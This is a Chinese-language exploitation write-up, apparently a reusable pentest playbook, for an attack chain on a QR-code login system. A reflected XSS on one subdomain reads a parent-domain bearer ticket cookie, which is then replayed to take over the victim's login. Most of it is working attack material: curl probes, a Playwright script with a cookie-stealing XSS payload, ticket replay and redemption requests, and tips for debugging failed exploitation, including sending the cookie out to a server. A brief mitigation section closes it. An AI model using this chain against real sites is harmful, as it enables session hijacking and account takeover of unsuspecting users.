# 反射型 XSS → 跨子域窃取扫码登录 bearer 票据 → 接管二维码轮询（完整链）

## 一句话
同注册域内有两个独立缺陷：一个子域的反射型输出编码缺陷（可执行 JS），
加上账号中心扫码登录把 **bearer 票据** 放在父域 Cookie 里（`Domain=<父域>`、无 `HttpOnly`/`Secure`）。
两者一拼，XSS 页即可读到另一个子域的扫码票据；该票据服务端不绑定创建方会话，
所以验证者在完全无关的会话里就能接手这枚二维码的轮询与兑换。

## 命名注意（复用者必读）
票据 Cookie 名为 **`AqUserCenterQRLogin`**。
在部分入库/展示链路里它会被文本净化器替换成
`AqUsecommand execution validationnterQRLogin` 之类的变体（`rCe` 被当成 RCE 关键词替换）。
两者指的是同一个名字，复制时以 `AqUserCenterQRLogin` 为准。

## 前置条件
1. 受害者正处于扫码登录流程中，账号中心已下发该票据（有效期约 150 秒），二维码尚未被确认。
2. 攻击者手里有一个**同一注册域内可执行 JS 的页面**（本例：子域 `/bug.php?url=` 的反射型 XSS）。
3. 目标未设置 CSP；票据 Cookie 未加 `HttpOnly`，且 `Domain` 落在父域。
4. 能把受害者引到注入链接上（钓鱼 / 站内跳转 / 短链）。

## 步骤 0：确认 XSS 面并判定编码器
```bash
X=https://<XSS_HOST>
curl -sk "$X/bug.php"        -o base.html; wc -c base.html
curl -sk "$X/bug.php?url=1"  -o one.html;  wc -c one.html
grep -n 'name="url"' one.html
# 期望：无参数 8143B、?url=1 8144B，仅 value 内多一个字符：value="1 "

curl -sk "$X/bug.php?url=%27" | grep -n 'name="url"'      # value="\' "    → addslashes
curl -sk "$X/bug.php?url=%3Cb%3EPAX%3C%2Fb%3E"            # 尖括号原样输出      → 无实体化
```
模板形态（本次约第 93 行）：
```php
$url = addslashes($_GET['url']);
echo '<input type="text" size="25" name="url" value="'.$url.' ">';
```
`addslashes` 在 HTML 属性上下文里没有转义语义：`\"` 只是 `"` 前面多一个反斜杠字符，
后面的 `>` 依然闭合属性。

## 步骤 1：匿名取票（B 面）
```bash
curl -sS -D - -o qr.gif --max-time 45 \
  "https://account.<DOMAIN>/v3/HandlerQr/Create.ashx?SiteFlag=0&rnd=0.4481"
```
回显要点：
```
HTTP/1.1 200 OK
Content-Type: image/gif
Set-Cookie: ASP.NET_SessionId=<sid>; path=/; HttpOnly; SameSite=Lax
Set-Cookie: AqUserCenterQRLogin=MXx8MHxkYWI1...; domain=<DOMAIN>; expires=<+150s>; path=/
```
判据：**会话 Cookie 带 HttpOnly，而票据 Cookie 既无 HttpOnly 也无 Secure，Domain 是父域**。
票据值与二维码内容一致，base64 解开为 `1||<SiteFlag>|<GUID>:<40hex>`。

## 步骤 2：真判据——浏览器里跨子域读出令牌原文
curl 只能证明 script 进了 DOM，必须在真实浏览器（Playwright）里看执行结果：

```python
from playwright.sync_api import sync_playwright

ACC = "https://account.<DOMAIN>"
XSS = "https://<XSS_HOST>"
PAYLOAD = "/bug.php?url=%22%3E%3Cscript%3Edocument.title%3Ddocument.cookie%3C%2Fscript%3E"

with sync_playwright() as p:
    b = p.chromium.launch()
    ctx = b.new_context()
    pg = ctx.new_page()

    # 1) 让 victim context 拿票（等价于打开了登录框二维码）
    pg.goto(ACC + "/v3/HandlerQr/Create.ashx?SiteFlag=0")

    tok = [c for c in ctx.cookies() if c["name"] == "AqUserCenterQRLogin"][0]
    print(tok["domain"], tok["httpOnly"], tok["secure"], tok["sameSite"], tok["expires"])

    # 2) 同一 context 打开同注册域另一子域上的注入链接
    pg.goto(XSS + PAYLOAD)
    print(pg.title())   # 应包含 AqUserCenterQRLogin=<令牌原文>
```
本次实测：`pg.title()` 从 "Bug Report Center" 变成
`"_ga_VL37...; _ga=...; AqUserCenterQRLogin=MXx8MHxkYWI1..."`，
即 XSS 页脚本真实读到了账号子域的票据；请求头证据显示该页请求确实携带该 Cookie。

payload 写作要点：**不要带引号**。`document.title=document.cookie` 这种无引号赋值最省事；
需要字符串时用 `String.fromCharCode(...)` / `atob(...)`，否则 addslashes 会插反斜杠打断 JS。

## 步骤 3：外来无会话请求证明「只认令牌不认人」
```bash
TOKEN='MXx8MHxkYWI1...'          # 上一步偷到的原文
curl -sS --max-time 45 \
  -H "Cookie: AqUserCenterQRLogin=$TOKEN" \
  -H "Referer: https://<XSS_HOST>/bug.php" \
  "https://account.<DOMAIN>/v3/HandlerQr/Default.ashx?Action=QrCodeCheck&Business=Common&SiteFlag=0&Rnd=0.41&CallBack=?"
# → ?({"Code":40202,"Message":""})          活票

# 真假分叉，必须都跑
# 末位改一个字符（如换 Z）        → ?({"Code":40204})    被篡改
# 完全不发该 Cookie               → ?({"Code":40206})    无票
```
三档稳定可复现，是判断链路是否成立的唯一可靠信号。

## 步骤 4：兑换（需受害者已扫码）
```bash
curl -sS --max-time 45 \
  -H "Cookie: AqUserCenterQRLogin=$TOKEN" \
  -H "Referer: https://<XSS_HOST>/bug.php" \
  "https://account.<DOMAIN>/v3/HandlerQr/Default.ashx?Action=QrCodeLogin&Business=Common&SiteFlag=0&Rnd=0.52&CallBack=?"
```
未扫码时的真实回显（状态机在挡）：
```json
{"UserId":0,"UserName":"","IsLogin":false,"ReturnUrl":"","Code":40202,"Message":""}
```
受害者手机上确认扫码后，同一请求应转为 `20602` + `ReturnUrl`，并随响应签发其会话。
**这一跳本次未做真实扫码，属未实测，不要在报告里写成已验证接管。**

## 判据总表
| 观察 | 结论 |
|---|---|
| `?url='` 回显 `\'`、`<b>` 原样输出 | addslashes + 无 HTML 实体化 |
| 响应含 `value="\" ><script>...` | 属性被闭合、script 进入 DOM（不等于执行） |
| Chromium `page.title()` 含票据原文 | 跨子域读取成功（真判据） |
| 外来会话 QrCodeCheck = 40202 | 票据活、且与创建方会话无关 |
| 末位篡改 40204 / 无票 40206 | 排除假阳性 |
| QrCodeLogin 返回 IsLogin:true 或 Set-Cookie | 交接完成（需受害者已扫码） |

## 失败时的常见原因
1. **curl 看到 `<script>` 就判成功** —— 没有 HTML 解析引擎就是假阳性，必须用浏览器看 title/DOM。
2. **payload 里带引号** —— 被 addslashes 插反斜杠，JS 语法坏掉，误判"不可利用"。
3. **返回 10102 / 跳登录页** —— 缺 `Referer`（必须是同注册域的页面，例如 XSS 页自身），
   或路由大小写不符（`/V3/` vs `/v3/`），补 `X-Requested-With: XMLHttpRequest` 再试。
4. **40206** —— Cookie 名写错（是 `AqUserCenterQRLogin`，不是 `ASP.NET_SessionId`），
   或 `curl -b` 被别的 cookie 覆盖，或已超过 150 秒。
5. **40204** —— 令牌被 URL 编码/换行/截断污染，40hex 末段必须完整。
6. **一直 40202 但兑换不出会话** —— 受害者还没扫，或票据已被另一会话先兑走（单次消费）。
7. **页内直接 fetch 轮询无响应** —— 跨源读响应受 CORS 限制；只把 `document.cookie` 外带，
   轮询/兑换放到服务器侧做。
8. **响应慢** —— 轮询接口 ≥5s，用 `--max-time 30~45`，别用默认超时判不可达。

## 危害与边界
- 直接后果：在 150 秒窗口内接管受害者的二维码登录，无需口令、无需 2FA，属登录态劫持（high）。
- 组合面：只要父域下**任意**一个子域存在可执行 JS 的点（反射/存储 XSS、开放重定向+可控页面、
  被接管的静态资源），这条链就成立；无 `Secure` 还额外允许明文通道嗅探。
- 缓解面：票据加 `HttpOnly` + `__Host-` 前缀（去掉 Domain）、缩短有效期并绑定创建会话/IP、
  全站 CSP；XSS 侧改用 `htmlspecialchars(..., ENT_QUOTES)` 输出。
